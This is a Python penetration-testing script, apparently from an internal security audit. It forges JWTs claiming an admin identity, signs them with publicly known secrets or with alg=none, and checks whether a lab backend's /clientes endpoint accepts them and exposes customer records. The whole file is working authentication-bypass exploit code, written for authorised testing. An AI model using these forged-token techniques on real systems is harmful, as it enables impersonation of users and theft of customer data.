#!/usr/bin/env python3
"""Prueba de forja de JWT (OWASP A02/A07). Se ejecuta dentro de atlas-kali.
Lee secretos candidatos (uno por linea) desde /tmp/secretos.txt: valores publicos
(README, valor por defecto del codigo y del docker-compose). Nunca imprime el secreto,
solo su origen. Si el backend acepta un token firmado por el atacante con un secreto
publico, cualquiera puede suplantar a cualquier usuario de cualquier empresa."""
import json, sys, time
import jwt, requests

API = "http://atlas-backend:4000"
claims = {"usuarioId": 1, "nombreUsuario": "admin", "empresaUsuarioId": 1, "empresaId": 1,
          "iat": int(time.time()), "exp": int(time.time()) + 600}
resultados = []

def probar(etiqueta, token):
    r = requests.get(f"{API}/clientes", headers={"Authorization": f"Bearer {token}"}, timeout=30)
    ok = r.status_code == 200
    n = len(r.json()) if ok and isinstance(r.json(), list) else 0
    resultados.append({"prueba": etiqueta, "status": r.status_code, "aceptado": ok, "clientes_expuestos": n})
    print(f"{etiqueta:55s} -> HTTP {r.status_code} {'ACEPTADO (token forjado valido)' if ok else 'rechazado'}")

for linea in open("/tmp/secretos.txt", encoding="utf-8"):
    if "|" not in linea:
        continue
    origen, secreto = linea.rstrip("\n").split("|", 1)
    probar(f"HS256 firmado con secreto de: {origen}", jwt.encode(claims, secreto, algorithm="HS256"))

# Algoritmo 'none' (token sin firma)
sin_firma = jwt.encode(claims, key=None, algorithm="none") if hasattr(jwt, "encode") else ""
probar("alg=none (token sin firma)", sin_firma)

json.dump(resultados, open("/auditoria/evidencias/03-explotacion/jwt-forja.json", "w"), indent=2, ensure_ascii=False)
